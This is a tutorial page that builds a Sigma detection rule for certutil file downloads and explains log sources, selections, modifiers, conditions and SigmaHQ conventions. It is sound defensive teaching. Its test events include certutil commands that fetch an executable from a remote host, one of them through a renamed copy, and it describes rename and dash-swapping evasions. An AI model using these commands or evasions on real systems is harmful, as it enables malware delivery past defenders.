---
icon: rule
title: Your first rule
description: A rule that catches certutil downloads, explained part by part.
badges: ["windows / process_creation"]
---

Certutil is a certificate tool that ships with every copy of Windows, and it can also [download files](https://lolbas-project.github.io/lolbas/Binaries/Certutil/). Attackers use it to fetch their second stage because it is signed by Microsoft and rarely blocked by application control. Administrators use it too, mostly to check certificate revocation lists, so a good rule has to tell the two apart.

This page builds that rule one part at a time, and the example below is the finished version.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="7-15"
title: Certutil download
id: 6a1f0d2e-0b9a-4a5e-9d55-2f5c1c3d7e01
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: img and cli
falsepositives:
  - Admin scripts that fetch certificate revocation lists
level: high
tags:
  - attack.command-and-control
  - attack.t1105
```
```json events
[
  {"_expect": true, "_note": "download", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -urlcache -f http://10.0.0.5/a.exe a.exe"},
  {"_expect": true, "_note": "renamed copy", "Image": "C:\\Users\\Public\\cu.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "cu /urlcache /f http://10.0.0.5/a.exe"},
  {"_expect": false, "_note": "hashing a file", "Image": "C:\\Windows\\System32\\certutil.exe", "OriginalFileName": "CertUtil.exe", "CommandLine": "certutil -hashfile setup.msi SHA256"}
]
```

The rule matches the first two events and ignores the third. The sections below explain why, starting with where the rule looks and ending with the fields that help the analyst who receives the alert.

<Steps>

### logsource

```yaml
logsource:
  product: windows
  category: process_creation
```

A detection is only useful if it runs against the right data, but every SIEM stores process starts differently. [Sysmon](/docs/sources) writes them as event 1, the Windows Security log writes them as event 4688, and Defender for Endpoint stores them in a table called `DeviceProcessEvents`. Sigma avoids naming any of these. The rule asks for the `process_creation` category on `windows`, and the [pipeline](/docs/pipelines) for your SIEM translates that into the right index, table or stream.

> [!WARNING] Use a standard log source
> This only works when the rule uses one of the [standard log sources](https://sigmahq.io/docs/basics/log-sources.html). A custom category such as `windows_process` converts without an error, but no pipeline knows where to find it, so the query searches everything or nothing.

### Selections

```yaml
img:
  - Image|endswith: '\certutil.exe'   # either this
  - OriginalFileName: CertUtil.exe    # or this
```

Attackers know that defenders watch for `certutil.exe`, so they often [copy the binary to a new name](https://attack.mitre.org/techniques/T1036/003/) before running it. A rule that only checks the file name misses those copies.

The `img` selection solves this with two alternatives. `Image` checks the path on disk, and `OriginalFileName` checks the name recorded in the file's PE header, which stays the same when the file is renamed. The second test event is a renamed copy called `cu.exe`, and it still matches.

The structure decides how the alternatives combine. Keys inside one map must all match, so a map works as AND. Items in a list need only one match, so a list works as OR. Here `img` is a list of two single-key maps, which reads as "the path ends with certutil.exe, or the original name is CertUtil.exe".

> [!FIELD] Huntress, 2021
> In the Kaseya supply chain attack, the REvil payload script copied certutil to `C:\Windows\cert.exe` and used it to decode `agent.crt` into the ransomware dropper ([Huntress](https://www.huntress.com/blog/rapid-response-kaseya-vsa-mass-msp-ransomware-incident), [SigmaHQ rule](https://github.com/SigmaHQ/sigma/blob/master/rules-emerging-threats/2021/TA/Kaseya-Supply-Chain/proc_creation_win_apt_revil_kaseya.yml)). A check on `OriginalFileName` sees through the rename, but this rule would still miss it, because `-decode` is a different switch. SigmaHQ covers it in a [separate rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_decode.yml).

### Modifiers

The `cli` selection looks for the download switch in the command line. Windows programs accept switches with a dash or a slash, and attackers swap between them, or use Unicode dashes that look the same, to slip past string matches. The `windash` modifier expands each value into every one of those forms, so `-urlcache` also matches `/urlcache`.

| Modifier | What it matches | Example |
|---|---|---|
| `contains` | The value anywhere in the field | `CommandLine\|contains: 'urlcache'` |
| `startswith`, `endswith` | The value at the start or end | `Image\|endswith: '\certutil.exe'` |
| `all` | Every value in the list, instead of any one | `CommandLine\|contains\|all: [' -enc', 'bypass']` |
| `windash` | `-`, `/` and the Unicode dashes | `-urlcache` and `/urlcache` |
| `re` | A regular expression, case-sensitive unless you add `\|i` | `CommandLine\|re\|i: '\s-e(nc)?\s'` |
| `cidr` | An IPv4 or IPv6 range | `DestinationIp\|cidr: 10.0.0.0/8` |
| `exists` | The presence of a field, whatever its value | `ParentImage\|exists: false` |
| `fieldref` | The value of another field in the same event | `TargetUser\|fieldref: SubjectUser` |
| `base64offset` | A string inside Base64, at any of its three offsets | `CommandLine\|base64offset\|contains: 'http'` |

Sigma compares values without regard to case unless you add `cased`. Not every backend keeps that promise, because some query languages compare case by default. The [SQLite](/docs/sqlite) and [Elastic](/docs/elastic) tracks show where the difference appears and how to work around it.

### condition

```yaml
condition: img and cli
```

The condition joins the selections into one decision. This rule needs both the right binary and the download switch, because either one alone is too common. Certutil runs every day without downloading anything, and other tools accept a `-urlcache` switch.

Larger rules use `1 of img*` or `all of cli*` to refer to several selections by prefix. Exclusions use `not`, as in `selection and not filter`, and [Testing rules](/docs/testing) shows how to add one for a known false positive.

### Metadata

The detection logic decides when the rule fires. The metadata decides what happens next, because the analyst reads these fields first.

| Field | Why it matters |
|---|---|
| `id` | A UUID that tuning, suppressions and tickets refer to. Generate a new one for every rule and never reuse it. |
| `level` | Routes the alert. Reserve `high` and `critical` for alerts that should wake someone up. |
| `tags` | [ATT&CK](https://attack.mitre.org/techniques/T1105/) technique IDs, which coverage maps and reports read. |
| `falsepositives` | The benign causes you know about, so the analyst checks those first. |

</Steps>

> [!TIP] Remove a modifier and watch the events
> Delete `|windash` from the live rule above. The renamed copy stops matching, because its command line uses `/urlcache` and the rule now only looks for `-urlcache`.

## SigmaHQ conventions

The SigmaHQ repository reviews thousands of rules from different authors, and it has settled on a few habits that make rules easier to share and tune. They are worth following in a private repository too, because the people who maintain your rules change over time.

Filters are named after the reason they exist. `filter_main_*` holds exclusions that every environment needs, such as default operating system behaviour. `filter_optional_*` holds exclusions for software that only some environments run, so a team without that software can remove them safely.

```yaml
condition: selection and not 1 of filter_main_* and not 1 of filter_optional_*
```

The `falsepositives` field uses fixed words when there is nothing specific to say. Write `Unknown` when you know of no false positives and `Unlikely` when you expect none, because reviewers reject values such as `None` or `Pentest`.

Prerequisites go in `logsource.definition`. A note such as "Script Block Logging must be enabled" explains to the next reader why the rule finds nothing on a host that was never configured for it.

> [!FIELD] SigmaHQ, 2023
> Compare this page's rule with the upstream [Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml). It also accepts the `URL` verb and requires `http` somewhere in the command line, which drops `-verifyctl` runs against local files. Reading the upstream version of a rule before you write your own is the cheapest review you will get.

## Next

<Cards>
<Card title="Testing rules" icon="test" href="/docs/testing">Add a false positive to the tests and filter it out.</Card>
<Card title="SIEM guides" icon="hunt" href="/docs#siem-guides">See what changes when this rule runs on your platform.</Card>
</Cards>

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma conditions](https://sigmahq.io/docs/basics/conditions.html)
- [Sigma log sources](https://sigmahq.io/docs/basics/log-sources.html)
- [LOLBAS: Certutil](https://lolbas-project.github.io/lolbas/Binaries/Certutil/)
- [ATT&CK T1036.003: Rename System Utilities](https://attack.mitre.org/techniques/T1036/003/)
- [SigmaHQ: Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml)
- [SigmaHQ: REvil Kaseya Incident Malware Patterns](https://github.com/SigmaHQ/sigma/blob/master/rules-emerging-threats/2021/TA/Kaseya-Supply-Chain/proc_creation_win_apt_revil_kaseya.yml)
- [Huntress: Kaseya VSA mass MSP ransomware incident (2021)](https://www.huntress.com/blog/rapid-response-kaseya-vsa-mass-msp-ransomware-incident)
- [ATT&CK T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
- [SigmaHQ: Rule conventions](https://github.com/SigmaHQ/sigma-specification/blob/main/sigmahq/sigmahq-rule-convention.md)
- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
